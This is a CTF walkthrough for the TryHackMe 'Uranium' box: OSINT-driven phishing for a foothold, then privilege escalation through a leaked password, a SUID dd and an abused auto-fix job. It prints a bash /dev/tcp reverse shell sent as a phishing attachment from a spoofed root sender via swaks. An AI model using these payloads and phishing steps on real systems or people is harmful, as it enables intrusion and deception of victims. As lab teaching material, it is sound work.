#writeup #tryhackme #linux 

# README

> **Platform:** TryHackMe
> **Difficulty:** Hard
> **OS:** Linux
> **Target IP:** `10.114.148.80`
> **Date:** 2026-11-28

## Introduction

A phishing-themed Linux box built around cronjobs and services. The entire foothold hinges on OSINT from the company's Twitter/X account rather than a traditional web or service exploit — the target employee publicly describes exactly how he can be phished.

### Table of Contents
- [Scanning](#scanning)
- [Enumeration](#enumeration)
- [Gaining a Foothold](#gaining-a-foothold)
- [Privilege Escalation](#privilege-escalation)
- [Conclusion](#conclusion)

---

## Scanning

Before touching the machine, the room description points to an X (Twitter) account for an employee, `hakanbey`. His posts reveal the internal domain `uranium.thm`, which I added to `/etc/hosts`, and a key behavioral detail: he opens and runs any file named `application` that's emailed to him, directly in a terminal.

With that noted for later, I ran an initial scan to find open ports:

```bash
sudo nmap -A -O -sC -sV 10.114.183.224 > nmap.scan
```

```bash
cat nmap.scan
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-28 15:56 +0300
Nmap scan report for uranium.thm (10.114.183.224)
Host is up (0.067s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 a1:3c:d7:e9:d0:85:40:33:d5:07:16:32:08:63:31:05 (RSA)
|   256 24:81:0c:3a:91:55:a0:65:9e:36:58:71:51:13:6c:34 (ECDSA)
|_  256 c2:94:2b:0d:8e:a9:53:f6:ef:34:db:f1:43:6c:c1:7e (ED25519)
25/tcp open  smtp    Postfix smtpd
| ssl-cert: Subject: commonName=uranium
| Subject Alternative Name: DNS:uranium
| Not valid before: 2021-04-09T21:40:53
|_Not valid after:  2031-04-07T21:40:53
|_ssl-date: TLS randomness does not represent time
|_smtp-commands: uranium, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN, SMTPUTF8
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Uranium Coin
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).

Network Distance: 3 hops
Service Info: Host:  uranium; OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 1720/tcp)
HOP RTT      ADDRESS
1   65.33 ms 192.168.128.1
2   ...
3   67.31 ms uranium.thm (10.114.183.224)

Nmap done: 1 IP address (1 host up) scanned in 26.91 seconds
```

**Open ports:**

| Port | Service | Version                                   |
|------|---------|--------------------------------------------|
| 22   | SSH     | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3            |
| 25   | SMTP    | Postfix smtpd                              |
| 80   | HTTP    | Apache httpd 2.4.29 (Ubuntu) — "Uranium Coin" |

---

## Enumeration

### Web Enumeration

The site on port 80 ("Uranium Coin") didn't yield much beyond the default-looking homepage. `gobuster` directory and vhost brute-forcing turned up nothing actionable beyond `images/`, `assets/`, and `index.html` itself — this isn't where the foothold lives.

### SMTP Enumeration

Connected directly to port 25 with `telnet` to probe the mail server manually:

```bash
telnet 10.114.183.224 25
```

Confirmed `VRFY hakanbey` resolves to a valid mailbox, and that the server accepts mail from `root@uranium.thm` to `hakanbey@uranium.thm` — useful for crafting a believable "internal" phishing email later.

---

## Gaining a Foothold

Based on hakanbey's own post, he opens and runs any file named `application` sent to his mailbox, in a terminal. That's the entire attack surface here — no exploit needed, just a convincingly-named payload.

Created a file named `application` containing a bash reverse shell:

```bash
cat > application << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/192.168.135.22/4444 0>&1
EOF

chmod +x application
```

Started a listener:

```bash
nc -lvnp 4444
```

Sent the file as a genuine MIME attachment using `swaks`, rather than pasting the payload inline (which won't execute on its own):

```bash
swaks --to hakanbey@uranium.thm \
      --from root@uranium.thm \
      --server 10.114.148.80 \
      --port 25 \
      --header "Subject: Urgent: Wire Transfer" \
      --body "Please review the attached application." \
      --attach @application
```

After a short wait, got a callback on the listener:

```
connect to [192.168.135.22] from (UNKNOWN) [10.114.148.80] 53934
hakanbey@uranium:~$ ls
chat_with_kral4
mail_file
user_1.txt
```

![](Attachments/InitialAcces&UserFlag.png)

**User 1 flag:**

```bash
cat /home/hakanbey/user_1.txt
```

---

## Privilege Escalation

### Enumeration

Poking around `/var/log`, I found an interesting file: `hakanbey_network_log.pcap`, a network capture. I had read permission on it but not write/move permission on the directory, so a direct `mv` fails:

```bash
hakanbey@uranium:/var/log$ mv hakanbey_network_log.pcap /var/www/html
mv: cannot move 'hakanbey_network_log.pcap' to '/var/www/html/hakanbey_network_log.pcap': Permission denied
```

Worked around it by reading the file's contents out into a copy I do own, rather than trying to move the original:

```bash
cat hakanbey_network_log.pcap > /home/hakanbey/hakanbey.pcap
```

Verified the copy was identical with `md5sum` on both files:

![](Attachments/Md5Sum.png)

Then served it off the box and pulled it to my own machine for analysis:

```bash
# Target
python3 -m http.server 8000

# Attacker machine
wget http://10.114.148.80:8000/hakanbey.pcap
```

Opening it in Wireshark, there's a single TCP stream containing a plaintext password:

![](Attachments/WiresharkPass.png)

### Kral4

The password didn't work for SSH, but I remembered a binary in hakanbey's home directory, `chat_with_kral4`, that prompts for a password:

```bash
hakanbey@uranium:~$ ./chat_with_kral4
PASSWORD: MBMD1vdpjg3kGv6SsIz56VNG
kral4: hi hakanbey

-> hello
hakanbey: hello
kral4: how are you?

-> fine
hakanbey: fine
kral4: what now? did you forget your password again

-> yes
hakanbey: yes
kral4: okay your password is <REDACTED>, don't lose it PLEASE
kral4: i have to go
kral4 disconnected

connection terminated
```

The scripted conversation leaks kral4's password. With it, checked `sudo -l`:

![](Attachments/BashAsCral4.png)

Allowed to run `/bin/bash` as `kral4` via `sudo`:

```bash
sudo -u kral4 /bin/bash
```

![](Attachments/Kral4Shell.png)

**User 2 flag:**

```bash
cat /home/kral4/user_2.txt
```

![](Attachments/User2Flag.png)

### web → root

Checked `/var/mail` for kral4's mail, which I hadn't been able to read before:

```bash
kral4@uranium:/var/mail$ cat kral4
...
Subject: Hi Kral4

I give SUID to the nano file in your home folder to fix the attack on our
index.html. Keep the nano there, in case it happens again.
```

No `nano` binary with SUID set was present yet — but the mail implies the `web` user grants SUID on `nano` reactively, in response to `index.html` being modified. Searched for existing SUID binaries to confirm the mechanism:

```bash
find / -type f -perm -u=s 2>/dev/null
```

![](Attachments/SUIDFIND.png)

One entry stood out: `/bin/dd`, owned by `web`:

```bash
kral4@uranium:/var/mail$ ls -la /bin/dd
-rwsr-x--- 1 web kral4 76000 Apr 23  2021 /bin/dd
```

Since `dd` runs as `web` via its SUID bit, I can use it to overwrite `index.html` as `web`, which should trigger the automated "fix" that sets SUID on `nano`. First, placed a copy of `nano` in kral4's home directory so there's something for the automation to flag:

```bash
cp /bin/nano /home/kral4
echo "ez.lx" | /bin/dd of=/var/www/html/index.html
```

Shortly after, a new mail arrived from `root`:

```
Subject: Hi Kral4

I think our index page has been hacked again. You know how to fix it,
I am giving authorization.
```

Checking back on `/home/kral4/nano`, it now has the SUID bit set:

![](Attachments/nano.png)

### Exploitation

With SUID `nano` owned by `root`, reading the root flag is trivial:

```bash
./nano /root/root.txt
```

![](Attachments/RootFlag.png)

---

## Conclusion

What I learned/practiced in this room:

- OSINT (a target's own social media posts) can be a full foothold vector on its own — no software vulnerability required, just social engineering informed by reconnaissance.
- Sending real phishing payloads via SMTP requires proper MIME attachments (`swaks --attach @file`), not inline body text, for the payload to land as an executable file on the target.
- When direct file moves are blocked by directory permissions, `cat`-ing a file you can read into a destination you own is a simple way around read-only directories.
- A SUID binary like `dd`, even without any flags implying danger, can be used to write arbitrary files as its owning user — effectively a privileged file write primitive.
- Automated "self-healing" scripts/cronjobs (re-granting SUID on `nano` after detecting an `index.html` change) can be abused by deliberately triggering the condition they watch for.

Thank you for reading!
